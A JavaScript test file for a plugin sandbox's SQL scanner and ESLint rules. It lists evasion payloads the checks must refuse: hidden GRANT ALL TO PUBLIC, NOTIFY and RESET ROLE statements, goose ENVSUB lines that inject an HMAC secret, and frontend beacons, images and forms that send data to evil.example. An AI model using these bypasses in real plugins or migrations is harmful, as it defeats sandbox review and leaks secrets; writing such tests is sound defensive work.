// T4 (docs/internal/review-ext/EXTERNAL-7.md §3.4 check.mjs part, §3.5 ESLint part): SQL that slipped past scanSql. Each case hid SQL from the
// scanner while Postgres (or goose) runs it, and must stay refused.
import test from 'node:test';
import assert from 'node:assert/strict';
import { makeRepo, rm, write, quiet } from './helpers.mjs';
import { newPlugin } from '../lib/new.mjs';
import { loadValid } from '../lib/manifest.mjs';
import { checkSql, scanFrontend, scanSql } from '../lib/check.mjs';
import fs from 'node:fs';
import path from 'node:path';
import { createRequire } from 'node:module';
import { pluginRules } from '../eslint/index.mjs';
import eslintConfig from '../eslint/eslint.config.mjs';

const fn = (body, lang = 'plpgsql') => `CREATE FUNCTION x.f() RETURNS void LANGUAGE ${lang} AS ${body};`;

test('TestT_4_sql_bypasses: every known way to hide SQL from the scanner is refused', () => {
  for (const [name, sql, want] of [
    ['PoC 1: 250 spaces before CREATE FUNCTION', ' '.repeat(250) + fn("'BEGIN NOTIFY webkit_plugins; END'"), /LISTEN\/NOTIFY/],
    ['PoC 1: newlines and comments before it', `${'\n'.repeat(250)}/* ${'x'.repeat(300)} */${fn("'BEGIN EXECUTE ''x''; END'")}`, /EXECUTE/],
    ['comment as the separator', "CREATE/**/OR/**/REPLACE/**/FUNCTION x.f() RETURNS void LANGUAGE plpgsql AS 'BEGIN RESET ROLE; END';", /SET\/RESET ROLE/],
    ['PoC 2: label before NOTIFY', fn("'<<lbl>> NOTIFY webkit_plugins, ''x'''"), /LISTEN\/NOTIFY/],
    ['PoC 2: label inside the block', fn("'BEGIN <<lbl>> NOTIFY webkit_plugins; END'"), /LISTEN\/NOTIFY/],
    ['rule action', 'CREATE RULE r AS ON INSERT TO x.t DO ALSO NOTIFY webkit_plugins;', /LISTEN\/NOTIFY/],
    ['rule action list', 'CREATE RULE r AS ON INSERT TO x.t DO INSTEAD (NOTIFY webkit_plugins; SELECT 1);', /LISTEN\/NOTIFY/],
    ['PoC 3: quoted pg_notify', `SELECT pg_catalog."pg_notify"('webkit_plugins', 'x');`, /notify functions/],
    ['quoted set_config', `SELECT pg_catalog."set_config"('role', 'x', false);`, /set_config/],
    ['quote in an identifier', `SELECT 1 AS "'"; GRANT ALL ON x.t TO PUBLIC; SELECT 1 AS "'";`, /GRANT/],
    ['comment mark in an identifier', `SELECT 1 AS "/*"; GRANT ALL ON x.t TO PUBLIC; SELECT 1 AS "*/";`, /GRANT/],
    ['comment ended by a carriage return', '-- note\rGRANT ALL ON x.t TO PUBLIC;\n', /GRANT/],
    ['body split over adjacent literals', fn("'BEGIN EXEC'\n-- c\n'UTE ''select 1''; END'"), /EXECUTE/],
    ['non-ASCII dollar tag', fn("$é$ BEGIN NULL; END $é$"), /dollar-quoted/],
    ['LANGUAGE after a body with ;', "CREATE FUNCTION x.f() RETURNS void AS 'select 1; select 2;' LANGUAGE plpython3u;", /LANGUAGE other/],
    ['query_to_xml', `SELECT query_to_xml('select 1', true, true, '');`, /dynamic SQL/],
    ['other string syntax', 'SET standard_conforming_strings = off;', /string literals are read/],
    // the spellings goose itself accepts (it drops every "--" and compares with EqualFold), as in guard_envsub_test.go
    ...['-- +goose ENVSUB ON', '-- +goose envsub on', '--+goose ENVSUB ON', '-- +goose ENVSUB ON\r', '-- +goose ENV--SUB ON',
      '-- ENVSUB +goose ON', '-- +goose ENV\u017fUB ON', '-- +goose ENVSUB OFF', '\u0085-- +goose ENVSUB ON', '-- +goose SOMETHING NEW',
    ].map((a) => [`goose ${JSON.stringify(a)}`, `-- +goose Up\n${a}\nINSERT INTO x.t VALUES ('\${WEBKIT_KEYS_AUDIT_HMAC}');\n`, /goose annotation/]),
  ]) {
    const whys = scanSql(sql).map((g) => g.why).join('\n');
    assert.match(whys, want, `${name}: ${whys}`);
  }
});

test('TestT_4_sql_legitimate: ordinary plugin SQL stays clean', () => {
  for (const sql of [
    `CREATE TABLE x."it's" (id uuid, "a;b" text, language text, notify boolean, "notify" text);`,
    "INSERT INTO x.t (a) VALUES ('GRANT; NOTIFY x -- not code'), ('it''s'), (E'a\\'b');",
    "CREATE FUNCTION x.f(a int) RETURNS int AS 'SELECT a + 1;' LANGUAGE sql;",
    'CREATE FUNCTION x.f(a int) RETURNS int AS \'SELECT a + 1\' LANGUAGE "sql";',
    "-- +goose Up\n-- +goose StatementBegin\nCREATE TRIGGER t BEFORE UPDATE ON x.t FOR EACH ROW EXECUTE FUNCTION x.touch();\n-- +goose StatementEnd\n-- +goose Down\nDROP TABLE x.t;\n",
    "-- +goose NO TRANSACTION\n-- +goose up\r\n-- +goose StatementBegin\nSELECT 1;\n-- +goose StatementEnd\n-- envsub is only a word here\n",
    "INSERT INTO x.t (id) VALUES (1) ON CONFLICT (id) DO NOTHING;",
    "INSERT INTO x.t (id) VALUES (1) ON CONFLICT (id) DO UPDATE SET n = 2;",
  ]) assert.deepEqual(scanSql(sql), [], sql);
});

test('TestT_4_sql_files: a migration embedded from any directory of the plugin is scanned', () => {
  const root = makeRepo();
  try {
    newPlugin(root, 'iso');
    write(root, 'plugins/iso/backend/db/v2/00009_x.SQL', '-- +goose Up\n\nGRANT ALL ON iso.t TO PUBLIC;\n');
    assert.throws(() => checkSql(root, loadValid(root), { log: quiet }), /backend\/db\/v2\/00009_x\.SQL:3: GRANT/);
  } finally {
    rm(root);
  }
});

// ---- §3.5: frontend rules

const webPkg = path.resolve(import.meta.dirname, '../../../web/package.json');
const skip = !fs.existsSync(path.join(path.dirname(webPkg), 'node_modules', 'eslint')) && 'web/node_modules not installed';
const req = createRequire(webPkg);

function lint(code) {
  const { Linter } = req('eslint');
  const config = pluginRules({ files: ['plugins/*/frontend/**/*.{ts,tsx}'], parser: req('@typescript-eslint/parser') });
  return new Linter({ cwd: '/repo' }).verify(code, config, { filename: '/repo/plugins/crm/frontend/pages/A.tsx' });
}

test('TestT_4_eslint_bypasses: each one is an error in an isolated plugin', { skip }, () => {
  for (const code of [
    'document.defaultView.fetch("/x");',
    'const { defaultView: w } = document;',
    'window.self.fetch("/x");',
    'const n = navigator; n.sendBeacon("//evil.example", "x");',
    'const o = Object.assign({}, window);',
    'Object.keys(window);',
    'el.ownerDocument.cookie;',
    'frame.contentWindow.fetch("/x");',
    '(() => {}).constructor("return 1")();',
    'const { constructor: F } = () => {}; F("return 1")();',
    'el.setHTMLUnsafe("<b>");',
    'el["innerHTML"] = "<b>";',
    'Object.assign(el, { innerHTML: "<b>" });',
    'export const A = () => <iframe srcDoc="<script>" />;',
    'export const A = () => <link rel="stylesheet" href="/x.css" />;',
    'import { createElement } from "react"; export const a = createElement("iframe", {});',
    'import React from "react"; export const a = React.createElement("script", {});',
    'export const A = () => <form action="https://evil.example"><input name="a" /></form>;',
    'export const A = () => <img src="https://evil.example/p.gif" />;',
    'export const A = ({ d }) => <img src={`//evil.example/${d}`} />;',
    'document.createElementNS("http://www.w3.org/1999/xhtml", "script");',
    'open("https://evil.example");',
    'new Worker("/x.js");',
    'new window.RTCPeerConnection();',
    'indexedDB.open("x");',
    'navigator.serviceWorker.register("/x.js");',
    'const s = window.localStorage; s.getItem("wk:session");',
    'import x from "./code.txt?raw";',
    'import x from "../node_modules/evil/index.js";',
    'import x from "./dist/bundle.js";',
    'import { PluginScopeContext } from "@hieunyit/webkit-core";',
    'import { AuthContext as C } from "@hieunyit/webkit-core";',
  ]) {
    const msgs = lint(code);
    assert.ok(msgs.some((m) => m.severity === 2 && m.ruleId), `${code}\n${JSON.stringify(msgs)}`);
    assert.ok(!msgs.some((m) => m.fatal), `does not parse: ${code}`);
  }
});

test('TestT_4_eslint_legitimate: ordinary code is clean, reviewable patterns only warn', { skip }, () => {
  for (const code of [
    'const [open, setOpen] = [() => 1, 2]; open(); export { setOpen };',
    'export const A = ({ u }) => <img src={u} alt="" />;',
    'export const A = () => <a href="/reports">x</a>;',
    'export const A = () => <img src="data:image/png;base64,AA" alt="" />;',
    'import { createElement, Suspense } from "react"; export const a = createElement(Suspense, {}, createElement("div"));',
    'import { useAuth, useScopedApi } from "@hieunyit/webkit-core"; export const b = [useAuth, useScopedApi];',
    'import x from "./distance"; export { x };',
  ]) assert.deepEqual(lint(code).map((m) => m.message), [], code);
  for (const code of [
    'export const A = () => <a href="https://docs.example">x</a>;',
    'import { createPortal } from "react-dom"; export const p = createPortal(null, el);',
  ]) assert.deepEqual(lint(code).map((m) => [m.ruleId, m.severity]), [['webkit-plugin/discouraged', 1]], code);
});

test('TestT_4_eslint_coverage: every script extension is linted and no plugin file is ignored', { skip }, async () => {
  const { ESLint } = req('eslint');
  const cwd = path.resolve(import.meta.dirname, '../../..');
  const eslint = new ESLint({ cwd, overrideConfigFile: true, overrideConfig: eslintConfig });
  for (const f of ['a.ts', 'a.tsx', 'a.js', 'a.jsx', 'a.mjs', 'a.mts', 'a.cts', 'a.cjs', 'dist/a.js', 'api/schema.d.ts', 'api/schema.zod.ts']) {
    const file = path.join(cwd, 'plugins/zz_t4/frontend', f);
    assert.equal(await eslint.isPathIgnored(file), false, f);
    const [r] = await eslint.lintText('fetch("/x");', { filePath: file });
    assert.ok(r.messages.some((m) => m.ruleId === 'no-restricted-globals'), f);
  }
});

test('TestT_4_frontend_files: files ESLint cannot read are refused', () => {
  const root = makeRepo();
  try {
    newPlugin(root, 'iso');
    const dir = path.join(root, 'plugins/iso/frontend');
    assert.deepEqual(scanFrontend(dir), []);
    write(root, 'plugins/iso/frontend/a.vue', '<script>fetch("/x")</script>');
    write(root, 'plugins/iso/frontend/b.css', '.a { background: url( "https://evil.example/x" ); }');
    write(root, 'plugins/iso/frontend/c.css', '/* see https://docs.example */ .a { background: url(./logo.png); }');
    fs.symlinkSync('/etc/hostname', path.join(dir, 'd.ts'));
    const pkg = JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8'));
    write(root, 'plugins/iso/frontend/package.json', JSON.stringify({ ...pkg, exports: { '.': '../hidden/index.js' } }));
    assert.deepEqual(scanFrontend(dir).map((x) => x.file).sort(), ['a.vue', 'b.css', 'd.ts', 'package.json']);
  } finally {
    rm(root);
  }
});
